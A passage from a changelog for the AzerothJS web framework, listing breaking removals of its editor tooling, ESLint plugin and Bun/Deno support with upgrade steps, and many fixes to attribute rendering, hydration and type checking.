  documented; type a `ref` prop with `Ref` from `azerothjs`, or as a callback.

- A component whose name holds `.d.`, such as `Card.d.azeroth`, is an error, and so is an import of it.
  TypeScript reads such a name as a declaration file's, so the component was counted as checked and
  nothing in it was. A declaration written by hand for a component, `Card.d.azeroth.ts`, gives way to
  the component beside it. A project on a Windows network share is refused, as TypeScript 7 refuses it;
  map the share to a drive letter.

### Changed (create-azeroth, cli) - `create-azeroth` moves to its own repository and versions on its own

- **`create-azeroth` is developed and released from its own repository, on its own version
  line.** This repository no longer builds, tests or publishes it, and `npm create azeroth@latest`
  keeps working. New projects pin every `azerothjs` and `@azerothjs/*` package to the framework
  version that `create-azeroth` release was tested with, and `--framework <version>` pins another
  exact version. Scaffolding never queries the registry.

- **`azeroth upgrade` no longer moves a `create-azeroth` pin to the framework version**, since the
  two no longer share one.

### Removed (eslint-plugin, compiler, create-azeroth) - `@azerothjs/eslint-plugin` is no longer part of AzerothJS - BREAKING

- **`@azerothjs/eslint-plugin` is removed and gets no further releases.** Its rules
  `azeroth/no-self-write-in-effect`, `azeroth/require-effect-disposal` and `azeroth/handler-call`,
  and its `.azeroth` processor and parser, are gone. By maintainer decision this skips the
  deprecation cycle that [VERSIONING.md](VERSIONING.md) describes. The versions already on npm stay
  installable, but they depend on `@azerothjs/language-server`, which this release also removes.
  Every `create-azeroth` project up to 2.1.0 lists the plugin: frontend projects and fullstack
  applications since 1.0.0-beta.1, backend projects and fullstack servers since 1.1.0.

- **Remove the plugin before you upgrade.** In each package that lists it (both `application/` and
  `server/` in a fullstack project):

  - Remove `@azerothjs/eslint-plugin` from `devDependencies`.
  - In `eslint.config.ts` (`eslint.config.js` in projects created before 1.1.0), remove its import,
    the `...azeroth.configs.recommended` spread, any `plugins: { azeroth }` entry, every setting for
    the three rules above, any `processor: 'azeroth/azeroth'`, and any block whose `files` is
    `['**/*.azeroth/*.ts']`. ESLint refuses to load a config that turns on a rule, or names a
    processor, from a plugin it does not have.
  - Delete `eslint-disable` comments that name the three rules. ESLint reports a directive for an
    unknown rule as an error.
  - Stop handing `.azeroth` files to ESLint by name, as a lint-staged glob or an editor's file list
    does (WebStorm's "Run for files" setting). No configuration matches them any more, so ESLint
    warns about each one.

  Then run `azeroth upgrade`. If you upgraded first, its `npm install` failed with ETARGET on
  `@azerothjs/eslint-plugin`, because that version does not exist, and the other pins are already
  rewritten. Make the changes above, run `npm install` yourself (`azeroth upgrade` now reports
  nothing to do), then run `azeroth doctor`.

- **What `azeroth check` still reports.** It runs `azeroth-tsc`, which reports markup errors, markup
  lint warnings, the compiler's semantic diagnostics and type errors in every `.azeroth` file,
  including an effect that writes the state it reads and a handler that is called while the
  element is built. ESLint no longer lints `.azeroth` files, so your own and type-aware rules and
  `eslint --fix` stop reaching them. The three rules no longer check `.ts` files, and
  `azeroth check` no longer reports `azeroth/markup-indent`. The Vite plugin still warns about it
  during dev and build.

- **`@azerothjs/compiler` lint warnings no longer carry a fix.** `LintWarning.fix` and the `LintFix`
  type are gone. `lintSource` and `lintMarkup` report the same codes, messages and spans. The fix
  existed so the plugin could apply markup lint fixes through `eslint --fix`.

- **The syntax stability policy no longer requires ESLint coverage** for a new keyword
  (`packages/compiler/STABILITY.md`, section 2.1, rule 4).

### Removed (http) - Bun and Deno are no longer supported - BREAKING

- **AzerothJS no longer supports serving on Bun or Deno.** The documentation no longer describes
  either, and the tests that started a real server on each are gone, so a release can stop working
  there without notice. This skips the deprecation cycle that [VERSIONING.md](VERSIONING.md)
  describes. No code was specific to either runtime, and no API changes. To stay on a supported
  runtime, serve with `serve(app)` from `@azerothjs/http/node` on Node 26 or later.

- **`toFetchHandler` stays**, for Cloudflare Workers, Vercel Edge and other standard Fetch hosts.

### Removed (create-azeroth, repository) - ESLint leaves new projects and the repository

- **New projects no longer include ESLint.** `create-azeroth` writes no `eslint.config.ts` and no
  ESLint dependencies (`eslint`, `@eslint/js`, `globals`, `typescript-eslint`, `jiti`).
  `npm run check` runs `azeroth-tsc` in a frontend project and `tsc --noEmit` in a backend one,
  and both in a fullstack project. `azeroth check` still runs `eslint .` in any project that has
  its own `eslint.config.*`, so an existing project keeps its lint.

- **This repository no longer lints with ESLint.** `npm run lint`, `npm run lint:fix`, the
  lint-staged pre-commit hook and the CI lint job are gone. `npm run verify` builds, typechecks,
  validates package metadata and runs the tests, and the pre-push hook runs the typecheck.

### Removed (editors, cli) - the VS Code extension and the JetBrains plugin

- **The VS Code extension and the JetBrains plugin are no longer part of AzerothJS.** Their
  sources are gone, releases no longer build or attach a `.vsix` or a plugin `.zip`, and they get
  no further updates.

- **`azeroth doctor` no longer compares an installed VS Code extension with the compiler.**

### Removed (typescript-plugin) - the TypeScript server plugin - BREAKING

- **`@azerothjs/typescript-plugin` is removed and gets no further releases.** It let an editor's
  TypeScript server resolve `.azeroth` imports inside `.ts` files. By maintainer decision this
  skips the deprecation cycle that [VERSIONING.md](VERSIONING.md) describes. Nothing replaces it:
  an editor now reports a `.ts` file's `.azeroth` imports as unresolved (TS2307), while
  `azeroth-tsc`, which `azeroth check` runs, still checks `.ts` and `.azeroth` files in one program
  with their real types.

- **Remove the plugin before you upgrade.** Every `create-azeroth` frontend project and fullstack
  `application/` since 1.0.0-beta.1 lists it. In each package that does, remove
  `@azerothjs/typescript-plugin` from `devDependencies` and its entry from
  `compilerOptions.plugins` in `tsconfig.json`. `azeroth upgrade` otherwise fails with ETARGET on
  it, as described for `@azerothjs/eslint-plugin` above.

### Removed (language-server, compiler, azerothjs, cli) - the language server; `azeroth-tsc` moves into `@azerothjs/compiler` - BREAKING

- **`@azerothjs/language-server` is removed and gets no further releases.** The
  `azeroth-language-server` LSP server and its editor features (completion, hover, navigation,
  rename, formatting, semantic highlighting, inlay hints, code lenses, colours, and the HTML and CSS
  services) are gone, together with its `./cli`, `./tsc`, `./docgen` and `./language-service`
  exports. By maintainer decision this skips the deprecation cycle that
  [VERSIONING.md](VERSIONING.md) describes. AzerothJS no longer provides editor intelligence for
  `.azeroth` files.

- **`azeroth-tsc` now ships with `@azerothjs/compiler`.** The command keeps its name and its flags,
  and `azeroth check` runs it from there. `runTsc`, `watchTsc`, `parseArgs` and the `TscOptions`,
  `TscResult` and `TscWatcher` types move to `@azerothjs/compiler/check`. `azeroth check` now
  type-checks every frontend that has `@azerothjs/compiler` installed; one without the language
  server used to skip the type check with a note.

- **Remove the language server before you upgrade.** Every `create-azeroth` frontend project and
  fullstack `application/` since 1.0.0-beta.1 lists `@azerothjs/language-server` in
  `devDependencies`; remove it there. Those projects already list `@azerothjs/compiler`.
  `azeroth upgrade` otherwise fails with ETARGET on it, as described for `@azerothjs/eslint-plugin`
  above.

- **`azeroth-docgen` is removed without a replacement**, along with `runDocgen`, `DocgenOptions`,
  `DocgenResult` and `generateComponentDocs`.

- **`@azerothjs/compiler` no longer exports the scanner toolkit, two parser helpers and the
  checker's internals.** The language server used them, or nothing did: `findMarkupStart`,
  `isWhitespace`, `isIdentStart`, `isIdentPart`, `skipBalanced`, `skipString`, `skipTemplate`,
  `skipRegex`, `skipLineComment`, `skipBlockComment`, `findConstructs`, `declaredName`,
  `loadNativeTs`, `adaptDiagnostics`, `AZEROTH_HANDLER_DECL`, `AZEROTH_REF_DECL`,
  `isRefTypeFailure` and the `NativeApi`, `NativeSnapshot`, `NativeProject`, `NativeProgram`,
  `NativeDiagnostic`, `NativeFileSystem`, `NativeUpdateParams` and `AdaptedDiagnostic` types.
  `CodeMapping.toGeneratedRange` is gone too. `createMarkupSearch`, `parseMarkup`,
  `generateVirtualCode`, the `VirtualCode` type and the rest of `CodeMapping` stay.

- **`azerothjs/semantics` no longer exports `EVENT_HANDLER_NAMES`**, the handler names the
  language server offered as completions.

- **The syntax stability policy no longer lists editor tooling** among what a new keyword updates
  in one change (`packages/compiler/STABILITY.md`, section 2.1, rule 4).

### Removed (compiler) - the TextMate grammar - BREAKING

- **`@azerothjs/compiler/azeroth.tmLanguage.json` is removed.** The compiler no longer ships a
  TextMate grammar for `.azeroth`, and its package no longer includes `syntaxes/`. By maintainer
  decision this skips the deprecation cycle that [VERSIONING.md](VERSIONING.md) describes. A Shiki or
  documentation setup that imported it can keep the copy published in `@azerothjs/compiler@2.1.0`.
  This removes only the highlighting grammar; the language specification, `GRAMMAR.md`, still
  ships with the package.

- **`@azerothjs/compiler` no longer exports its keyword tables** `RUNTIME_FN`, `WRAPPER_FN`,
  `DECLARATION_KEYWORDS`, `SECTION_WORDS` and the `ConstructKind` type, nor its re-export of
  `VOID_ELEMENTS` and `BUILTIN_COMPONENTS`. They existed for the grammar and the language server.
  `VOID_ELEMENTS` and `BUILTIN_COMPONENTS` remain exported by `azerothjs/semantics`.

### Removed (compiler, cli) - the declaration emitter and the `.azeroth/types` mirror - BREAKING

- **The Vite plugin's `emitDeclarations` option is removed**, with the hidden `.azeroth/types` mirror
  it wrote and its `azeroth/declarations-out-of-root` warning. The mirror let an editor or plain
  `tsc` see `.azeroth` types; `azeroth-tsc` checks `.ts` and `.azeroth` files together without it.
  By maintainer decision this skips the deprecation cycle that [VERSIONING.md](VERSIONING.md)
  describes. Remove the option from `vite.config`, delete the `.azeroth/` directory and its
  `.gitignore` line, and drop `./.azeroth/types` from `compilerOptions.rootDirs`: nothing refreshes
  a mirror left behind, and a stale one shadows the real component types of extensionless imports.

- **`@azerothjs/compiler` no longer exports `emitDeclarations`, `emitDeclarationsWithMap`, the
  `DeclarationOutput` type or `decodeMappings`.** Nothing replaces them.

- **`azeroth doctor` no longer checks the `.azeroth/types` mirror.**

### Fixed

- **A boolean on an attribute that has words for it is written as the word.** `draggable={ false }` was left
  out and `draggable={ true }` written empty, which HTML reads as neither, so an image or a link could always
  be dragged and anything else never. `false` was left out on `spellcheck`, `contenteditable`,
  `writingsuggestions`, `translate` and `autocorrect` too, and they stayed on. It is `"false"`, `"no"` and
  `"off"` now, in every render, for a literal, a variable, a spread and an update. `true` is a word too,
  `"true"`, `"yes"` or `"on"`, on `draggable`, `spellcheck`, `translate` and `autocorrect`: Firefox takes an
  empty `spellcheck` or `translate` for what the element around it says. A bare one is written as `true` is.

  `false` no longer means "no attribute" on these six. `translate={ code && 'no' }` turns translation off when
  `code` is false too: write `code ? 'no' : undefined`. The compiler warns of it (`azeroth/off-either-way`)
  where the condition is a comparison, a negation, or a prop, a state or a derived value declared as a boolean. A
  selector for the attribute alone, `[contenteditable]` or `[draggable]`, also matches an element that says false:
  write `[contenteditable=""]`, or `[contenteditable]:not([contenteditable="false"])`. One for the empty text, such as `[draggable=""]`
  or `[translate=""]`, no longer matches an element given `true`: write `[draggable="true"]`.

- **An ARIA attribute is given "true" or "false" only where ARIA has those words.** Every `aria-*` attribute
  was, so `<button aria-label={ icon && 'Close' }>` was named "false" when `icon` was. The 17 that take them,
  such as `aria-pressed`, `aria-expanded` and `aria-hidden`, are written as before; a bare `aria-pressed` in a
  template was empty in a client render and is `"true"` there too. On the others, such as `aria-label` and
  `aria-valuetext`, `false` is no attribute, and `true` or a bare one is empty. Write the text where "true" or
  "false" is to be read out.

- **`disabled`, `checked` and `selected` are the same on the server and in the browser.** `disabled=""` was
  served disabled and then enabled by hydration, and `checked=""` and `selected=""` were turned off the same
  way. A text in quotes is HTML's own, so they stay on. A value in braces counts by its truth, as it did in the
  browser: `0`, `NaN` and `''` are off, where the server and a literal in a template had them on. So
  `disabled={ locked ? '' : null }` is never on: write `disabled={ locked }`. Nor is `<Field disabled="">`, where
  a component hands the text on as a value: write a bare `disabled` there. A text such as `disabled="disabled"`
  stays as it is, where hydration emptied it. On an element without such a property, as in
  `<a disabled={ busy }>`, they are attributes in the browser too, so `a[disabled]` matches there as on a served
  page, and an update reaches the attribute the server wrote.

- **`0` and `NaN` leave a boolean attribute off.** `hidden={ row.done }` hid the element where a database gives
  0 for `done`, and `required={ 0 }` was required, in every render. That holds for every boolean attribute of
  HTML. `''` is on, as in HTML, except on `disabled`, `checked` and `selected`.

- **`value` is the same on the server and in the browser.** `undefined` showed the text "undefined" in an
  input, a textarea or an `<output>`, and `null` and `undefined` were the values "null" and "undefined" of an
  option or a button. No value is no attribute and an empty field now; an option without one is its text, and a
  checkbox posts "on". `true` and `false` are the texts "true" and "false" in a served page and as a literal
  too, and a bare `value` is empty, as in HTML. On a `<progress>`, a `<meter>` and an `<li>` no value, `false`,
  `NaN` and `Infinity` leave the attribute out, and a `<progress>` without it runs without an end: `undefined`
  and a number that is not finite threw in every client render, and `null` and `false` made it 0%. So write
  `started ? part : 0`, not `started && part`, for a bar that is empty at first, and a number for a full one:
  `true`, which was 1, is written empty. Anything else is written there as its text, as on the server, not as the
  number the property makes of it. On an element without a value of its own, such as a `<div>`, `value` is an attribute in
  the browser too and no longer a property: read it with `getAttribute('value')`. `innerHTML={ undefined }`
  shows nothing in the browser either.

- **`muted` mutes a video or an audio element built in the browser.** Only the attribute was written, which
  Chromium reads as it creates the element. A muted video in a `<Show>` branch, among a component's children or
  with a bound `muted` played with sound after a client navigation, and a change of the bound value did nothing
  in Chromium and WebKit. The property is written beside the attribute now. Where that changes the sound, it
  fires a `volumechange`. Hydration leaves the sound alone where the server wrote the right attribute, and an
  update where `muted` keeps its value, so it stays as the person has switched it.

- **Hydration no longer loads a frame, a video or an audio element twice.** It wrote every attribute again over
  the served element, so a frame was requested again and lost its state, and a playing video went back to its
  start. An attribute that holds its text already is left alone now. These are still written, and load again as
  before: an element with a `ref` or a handler of its own, such as `onLoad` or `onMouseEnter`, because it may
  have loaded before hydration and the write makes it tell once more; a custom element, whose attribute need
  not be its state; and a frame on a page the person came back to, where the browser shows the document it had
  then. A listener for `load` that is added from elsewhere, on a parent or by a selector, hears no second load,
  and one on `window` hears no second `message` from a frame that posts as it loads. Give the element a `ref`,
  and it loads again as before, or have the page ask the frame.
  Nor does hydration start a muted `<audio autoplay>` that Chromium leaves paused on a served page.

- **An update that gives `src` the text it has loads nothing again.** With `<iframe src={ '/frame?' + user.id }>`,
  a new `user` object with the same id made the frame start over, and so did a sound, a video or an image. To
  load the same address again, such as an image that failed, change its text, or write `el.src = el.src`. That is
  also how a new `sandbox`, `allow` or `referrerpolicy` reaches a frame that keeps its address: they count when it
  loads. A custom element is still given every text.

- `<select multiple="multiple">` is served with every option of its array value selected, as it is in the
  browser. Only `multiple` and `multiple=""` were.

- The check that refuses a URL the browser would run judges the text that is written. A value was turned into
  text twice, so an object that gives another text the second time passed as one URL and was written as the
  other.

- A literal in braces after a spread wins over it, as a variable does. `<button {...rest} disabled={ false }>`
  was disabled when `rest` said so.

- **A component can render itself in `azeroth check`.** A tree or a comment thread that renders itself, and
  a page that reads `useLoader(route)` from the route that loads it, were TS7022, TS7023 or TS7024,
  "implicitly has type any": a component's type was inferred from everything it renders and passes on. It
  is that of its root alone now. These are still inferred from all they hold: markup behind a `return` you
  write yourself, a fragment with a `{ }` in it, and a root whose type depends on its props, such as a
  generic component. What a loader gives was `any` in such a page, so `azeroth check` and the build now
  report a wrong prop made from it. Without `noImplicitAny`, code that calls a component gets `any` where
  the component's root is another component.

- A `resource` or a `stream` no longer starts a request for a page that is gone. Its `source`, or the
  code around it, can close the page while the page is still being built, for example by mounting the
  login page; the request started all the same and was aborted. `loading()` is `true` for such a
  resource, so the rest of the page is built as before. A stream whose key changes again in the same tick
  sends one request, for the last key, and none when its page goes away in that tick. An effect whose page
  goes away while it runs no longer leaves behind what it starts after that.

- A component that mounts something else in its own container while it is being built, such as the login
  page for an expired session, keeps that mount. `render()` put the old component beside it. `hydrate()`
  took it down and rendered the old component again when the served markup did not match, and could leave
  the old component's handlers or one of its values on it when it did. `render()` called from a component
  that hydrates also wrote `[object Object]`. Islands follow the same rule. A lazy route inside an island
  now comes alive once it has loaded, and so does a second lazy route on a page that leaves the first one
  while it hydrates. `render()` and `hydrate()` mount the new component although a cleanup of the old one
  throws, and throw after that. What a cleanup of the old component mounts in the container is taken down
  before the new one mounts, and its own cleanups run, which they never did.

- A cleanup that throws no longer leaves the wrong content on the page. The removed row of a `<For>` or a
  `<TransitionGroup>`, the content of a closed `<Portal>`, the last value of a `{ expr }` and the page
  `<Routes>` was leaving stayed visible, what should replace them did not show, and the cleanups after the
  failed one never ran. `<Show>`, `<Match>`, `<Dynamic>` and `<Suspense>` took their old side down and
  showed nothing until their next change. The old content now goes, the new content shows and every cleanup
  runs once. The first error goes where it went before, once the page is up to date: the write or the
  navigation throws it, or for a list, a `<Transition>` or a page of `<Routes>` the handler around it or
  `onUncaughtError` takes it. The errors of other rows and pages go to those handlers or are uncaught. Of
  several in one component, row or effect only the first is heard, as before.

- An `<ErrorBoundary>` shows its fallback although a cleanup of the failed child throws; inside another
  boundary that error then reaches the outer one. A `<Transition>` opens again after a leave that failed.
  A `transition` function of `<Routes>` that throws swaps the page at once, where the old page stayed.
  Content that fails while it is built in a `<For>`, `<TransitionGroup>`, `<Dynamic>`, `<Portal>` or
  `<Transition>` is undone: its cleanups never ran and its effects went on. An effect that its own cleanup
  stops no longer runs once more, and a list, a `<Transition>` or a page that goes away builds nothing
  again when one of its cleanups changes what it shows.

- The build's type check now reports a misspelled prop name or literal value that TypeScript offers
  a correction for, such as `<Card cuont={1} />` for `count` or `size="smal"` for `"small"`.
  TypeScript words these with a "Did you mean" correction, under codes the check ignored, so the typo
  passed the build while the same error without a correction failed it, and a misspelled required
  prop left the missing prop unreported too.

- The initial value of a typed `state` is checked as that of a plain variable. The checks wrote a cast
  around it, so a function with a block body, as in `state open: () => void = () => { ... };`, failed the
  build with a syntax error, `azeroth check` refused `state one: () => number = () => 1;`, and
  `state user: User = {}` passed it, as did a missing or an undeclared member. In an attribute, such as an
  event handler, a wrong initial value now fails the build too.

- `azeroth check` no longer takes a `state` that starts as `true`, `false` or a member of an enum for one
  that never changes. Where only a `bind:` on an element writes the state, as in
  `<input type="checkbox" bind:checked={ on } />`, it refused `on === true`, and `source: on && id`, the
  documented way for a `resource` to wait.

- The key of a `resource` or a `stream` is typed as its source writes it. In
  `resource page = ([id, tab]) => load(id, tab) with { source: [id, tab] };` TypeScript took the list for an
  array, so `id` and `tab` each had the type of either, and in `source: { page, sort: 'asc' }` it took `sort`
  for any text. It refused a fetcher that asks for the pair, or for `sort: 'asc' | 'desc'`. The same holds for
  `createResource`, and for `createStream` given a source and a fetcher. A function of your own that passes a
  source on can ask for it with the new type `AsWritten`. A fetcher that takes such a list for one of another
  length, compares a constant of its key with another one, or overwrites it, is an error now.

- The build's type check and `azeroth check` report type errors that TypeScript places on text the
  compiler writes around yours; both dropped most of them without a word. Found now, at your own text: a
  wrong value for a kebab-case prop, as in `<Card count={ 1 } data-size="smal" />`; a `bind:` whose value
  has another type than the prop, whose prop is misspelled, whose component declares no callback for it, or
  whose callback gives what the value can never be, such as an event for a text; and a render callback
  given to a component that takes no `children`, or takes one of other parameters. `azeroth check` also
  reports a wrong value of a `form` and a wrong `source` of a `resource` or a `stream`. A kebab-case
  attribute a component does not declare, such as `data-id`, is allowed, as in JSX. The build failed on one
  that was the tag's first attribute, and one anywhere hid a missing or a misspelled prop beside it. Another
  undeclared name, such as `on:click`, which a component ignores, is reported wherever it stands.

- A handler written beside a `bind:` that uses its callback, as in
  `<Field bind:value={ name } onInput={ log } />`, is type-checked with the binding it is composed with.
  `azeroth check` refused the pair as a repeated name where the handler came last, and of the two only the
  later one was checked against the callback the component declares.

- A handler beside a `bind:` of its event may be `null`, `undefined` or `false` for none, as any handler
  may. In `<input bind:value={ name } onInput={ props.onInput } />` every keystroke threw where the
  component was given no `onInput`.

- `Dynamic` takes a component with typed props. Its `component` was typed for components whose props are a
  `Record<string, unknown>`, so TypeScript refused one that requires a prop. `props` is now typed by the
  component, or by each one an expression may choose: a wrong value in it is reported, and in an object a
  misspelled name too. A missing prop is not, because TypeScript may see only one component of a choice.
  The props of a tag, and of a generic or an overloaded component, stay open. `component` also takes
  `undefined` and `false`, which render nothing. A function or a component that is itself generic over the
  component can no longer pass a plain record as `props`: cast the component there, as in
  `component={ view as (props: Record<string, unknown>) => MountNode }`.

- A value that holds markup is type-checked whole. In a typed `state`, a `store`, a `form`, a
  `resource`, a `stream` or a `selector`, the checks read the value only up to a comma, a quote or a
  brace in the markup, as in `store page = { title: <b>Hello, world</b>, count: 7 };`. They refused a
  valid module with an error about its markup or its syntax, or missed the rest of the value.

- A dependency of an `effect` may hold type arguments, as in
  `effect (read<string, number>(row), count) { ... }`. The list was split at every comma, so the effect got a
  getter for `read<string`, which threw as the component was set up. A line comment after a dependency no
  longer takes in the rest of the list.

- An attribute's value may end in a line comment, and so may a hole whose value reads no state. What the
  compiler wrote after the value became part of the comment, so the bundler refused the module with a
  syntax error in generated code. The name that a `let=` or an `index=` declares still stands alone.

- A declared name with a letter outside ASCII or a `\u` escape is refused wherever a declaration is compiled,
  and so is the name of a component, a `let=` or an `index=`. Only a letter after the first was reported, and
  only in a declaration of the component body. In a function, a hole or at module scope such a `state` compiled
  to a module that threw "is not defined", as one with an escape after its first letter did everywhere. A name
  that starts with the letter or the escape was left as it was written, which the bundler refused.

- A value named `component` may end its line without a semicolon. Where the next line starts with a name, as in
  `const kept = component` before `done()`, the build and `azeroth check` took the two for a component without
  a body.

- A component can destructure a prop under a string or a number, such as `{ 'data-id': id }`, and under a name
  with an accented letter. The first render threw "is not defined" for the name.

- A destructured prop that no getter can read is refused where it stands, by the build and by `azeroth check`: one
  under a computed or a bigint key, an entry of a list as in `{ rows: [first] }`, and a rest element inside
  another pattern. The first render threw "is not defined" for these names too.

- The error for a `<For>` row that is a component no longer says that the component renders a fragment. It says why a row
  is an element, and shows the row inside one, as in `<li><Row item={ item } /></li>`.

- A comment beside a name changes nothing in a hole or an attribute, as in
  `<p>{ title /* from the route */ }</p>`. The compiler took the pair for a computed value and wrote a getter
  and hydration markers for it. A path with a comment beside or in it, and a list or an object after a
  comment, keep the getter they have always had: what stands behind them can change. `azeroth check` now
  reports a name, a path, a list or an object that cannot be rendered whether or not a comment stands beside
  it, and one whose name holds a letter outside ASCII. The warning for an element that is placed twice reads
  names the same way.

- A comment may stand before the dots of a spread, as in `<p { /* the rest */ ...rest }>`, which failed the
  build. A hole that starts with a line comment is no longer dropped in a file whose lines end in CR alone.
  A handler such as `onInput={ props.onPick /* optional */ }` beside a `bind:` may be false, as it may
  without the comment: it threw.

- A tag that names neither a component nor an element is refused where it opens, by the build and by
  `azeroth check`. `<My-Widget />` compiled to a subtraction; `<_x>` and `<$x>` were text in the browser and
  an error in a server render. The name of a custom element starts with a lower-case letter, as in
  `<my-widget />`. The rules for tags, attributes, handlers, lists and expressions now read the markup in a
  default value of a component's parameter as well; the compiler does not compile such markup yet.

- A `state` with options and no value compiles inside a function too, as in
  `state draft with { name: 'draft' };`. It became invalid JavaScript, which the bundler refused.

- A mistake in markup nested in a hole, an attribute or an option, such as a wrong closing tag, is reported
  where it is. Its place was counted from the start of the expression around it, so the build pointed at
  unrelated text near the top of the file. A tag with no closing tag after it is reported where it opens,
  not at the end of the file, and so is one left open inside a hole or an attribute, such as a forgotten
  `</li>` in a list: the element around it, or a comment further down, was blamed. An opening tag that never
  ends, as after a forgotten `}` of an attribute, is reported where it opens too. `azeroth check` ended with
  a stack trace at such a mistake in a hole or an attribute; it reports it now, and checks the other files.
  The dev server's error for markup that does not parse now says where the mistake is: with the type check
  on, which is the default, it had no line and no column.

- A type error in a `batch`, `untrack`, `effect` or `cleanup` block inside an attribute, such as an
  event handler, now fails the build like any other in the attribute. The build's type check skipped
  those blocks: `onClick={ () => save(5) }` failed for a `save` that takes a string, and
  `onClick={ () => { batch { save(5); } } }` passed.

- A `resource` or a `stream` no longer loses its `source` when the option is written as `{ source }` or
  in quotes, or when another option in the clause declares a `state` or another keyword with a
  `readonly` member or a constructor type in its annotation, as in
  `equals: (a, b) => { state seen: { readonly n: number } = { n: 1 }; ... }`. The compiled module passed
  the source among the options: a change of it loaded nothing for a resource, and a stream threw when it
  was created. A valid clause of either that holds markup no longer fails the build and `azeroth check`
  with false syntax errors.

- A `with { }` clause with a syntax error, such as a missing comma, fails the build and `azeroth check` at
  the error, for every keyword. A `resource` or a `stream` was compiled from what could be read of it, and
  `state made = 1 with { filter.page }` passed as `{ filter: filter().page }`.

- `azeroth check` now reports type errors in the `with { }` clause of a `store` or a `selector` where
  they stand, such as `selector picked = id with { equals: 5 }`. It dropped most of them and placed the
  rest at the value before the clause. A valid clause holding markup or a reactive block, such as an
  `equals` with an `untrack { }` block, no longer fails the build with a false syntax error.

- The build's type check no longer fails on a type error in a `satisfies` expression of your own
  outside an attribute. The check covers event handlers and component props, and `azeroth check`
  reports every other type error. Such a `satisfies` failed the build all the same where TypeScript
  reported the value rather than a property in it. One inside an attribute still fails the build, now
  as a prop type error at the place TypeScript reports, unless it stands between the tags of markup
  written there, as in `fallback={ <p>{ value satisfies Row }</p> }`.

- `azeroth check` now reports a type error over an expression that holds markup or a reactive block, such
  as `(ok ? <p>x</p> : null).textContent`, where the value may be null. It dropped most of these, and
  placed the rest at the start of the surrounding code.

- `azeroth check` and the build no longer call a failed `satisfies` of your own an event handler
  ("Event handler must be a function"). `azeroth check` now gives TypeScript's own message where
  TypeScript reports it; it used to point at the start of the surrounding code.

- A Vite build now fails when its type check throws. The plugin skipped every module whose check
  threw and the build passed without them; on TypeScript 6, one deeply nested expression could make
  every check of the build throw, so type errors in other components shipped. The error names each
  module whose check threw (one module can make the others throw) and lists the findings of the
  checks that finished; `typeCheck: false` builds without the check. While the build is already
  failing for another reason, that error is the one reported and the type check is a warning.

- `azeroth-tsc` finds a component imported through a `paths` alias, a package's `exports` or `imports`, or
  a linked package, and checks the props given to it. It reported the import as an error. So it did for a
  component that a package in the project re-exports from `node_modules`, when the project directory is
  reached through a link or spelled with Windows short (8.3) names.

- `azeroth-tsc -p tsconfig.json` checks the project's `.ts` files as well; it checked its components
  alone. `azeroth-tsc app -p app/tsconfig.json` no longer reports imports of components as missing.

- `azeroth-tsc` reports errors it found and dropped: a component whose props have nothing in common with
  what a spread gives (TS2559), whose overloads all refuse them (TS2769), or that is given `undefined`
  under `exactOptionalPropertyTypes` (TS2379), a spread of what is no object (TS2698), and a comment, a
  template string or a brace that is never closed. A file the tsconfig takes in that cannot be read is an
  error, where it was left out without a word.

- `azeroth-tsc --watch` answers what a run started then would answer. A pass did not see a `.ts` file
  created or a tsconfig edited since the start, failed from the deletion of a `.ts` file on, and checked a
  file against what a component it imports held in the pass before, so an error from a changed prop
  showed one pass late. Renaming a folder, saving a file while the first pass runs, and editing a file
  outside the directory that the project reads, such as an extended tsconfig or a linked package, now
  start a pass too.

- Compiled component slots now mount text and numbers on client navigation, update
  getter results in place, and retain DOM nodes returned from another window.
  `ErrorBoundary` can render text and multiple siblings in its fallback and protected
  content, including after a retry.

- Buffered server rendering now sends the ready Suspense branch for an empty watch
  list, a seeded result or a settled route loader. Hydration can retain input entered
  into that branch before startup. An unseeded resource still shows its fallback.

- Object shorthand in a row handler such as `save({ item, index })` now builds
  and reads the current row and index. Destructured prop defaults preserve
  expression precedence and can refer to other props, including renamed
  bindings. Rebuild affected components to use these compiler fixes.

- A component with a props parameter such as `p` now updates bare `p.title` text and
  attributes after hydration. JavaScript locals inside a `let=` or `index=` row can
  reuse the row name. Rebuild affected components and deploy their server and
  client output together. A new client hydrating an old page can replace an
  input when the old markup lacks the markers for a newly reactive field.
- Reactive names can also be used as class field names and loop labels. A named
  value export of a module-level reactive declaration now reports
  `azeroth/reactive-export` at the source. An exported reader function declared
  immediately after the binding exposes its current value.
- `azeroth build` reads the SSR entry's optional `locales` and `origin` exports.
  It writes each supported translation and uses the negotiated default for the
  unsuffixed page. Prefix builds can publish absolute alternate-language links.
- A missing negotiated translation renders live in the reader's language when a
  renderer is available. A static-only server reports when it serves the unsuffixed
  file. Without locale configuration, buffered and streamed pages render their
  content in the document shell's language before hydration.
- Hydrating a form now preserves drafts typed before startup when a label includes
  adjacent static text, a constant expression, an empty string or an array of strings.
  The browser adopts the existing text nodes. Server output stays byte-compatible.
- A structural mismatch now warns in production as well as development. The warning
  names the parent and the node where adoption stopped, and distinguishes a full
  client render from replacement of a single island.

- Refreshing a record in a compiled `Show`, a winning `Match`, or a selected fallback
  now preserves the mounted editor, focus, caret and draft. A genuine branch change
  replaces it. Code that relied on accidental remounts to refresh a setup snapshot or
  an explicit child factory should use a reactive markup expression for the changing
  content. A manual zero-argument `Show` child still refreshes on condition changes.
- A throwing branch cleanup now removes the outgoing Show, Switch or Dynamic content
  before the error reaches its caller. Reopening mounts one copy.

- Closing a `Show` and then reading its `let=` value in the same event now returns
  the last selected record, even if the branch never displayed it. A saved `Show`
  or `Match` accessor keeps its own showing's value after cleanup and reopening.

- A `Show` whose child receives the condition value now evaluates `when` once per
  sample on client render and hydration. Using a markup prop or children with
  `let=` previously mounted two extra invisible components and could start duplicate
  requests. Explicitly reading a markup prop twice still constructs two instances.

- Streamed widgets now hydrate with the data their own Suspense boundary awaited.
  A lazy widget before an eager sibling could show the sibling's data, write it
  into a shared cache, or throw during startup when the two values had different
  types. Keep the resources in each `on` list in the same order on both sides.
  The list is captured once per mount. A setup read can see loading until the
  boundary is adopted. Pages served across this wire-format change may fetch
  fresh data. An older browser bundle can rebuild the root and lose edits made
  before startup. An explicit refetch still waits for its own accepted result.

- Overlapping `refetch()` calls now wait for an accepted result for the resource's
  current key. A superseded response could previously release a caller with stale data
  or keep it waiting after the replacement arrived. An explicit refetch in the batch
  that constructs a seeded resource now runs after seed adoption.
- A cancelled stream resumes on its next distinct key or on explicit `refetch()`.
  Data buffered by a superseded reader can no longer appear in the next stream.

- A signal read by a field's synchronous rule or initial-value getter could restart its
  debounce or abort an in-flight async validation. Changing that signal alone now leaves
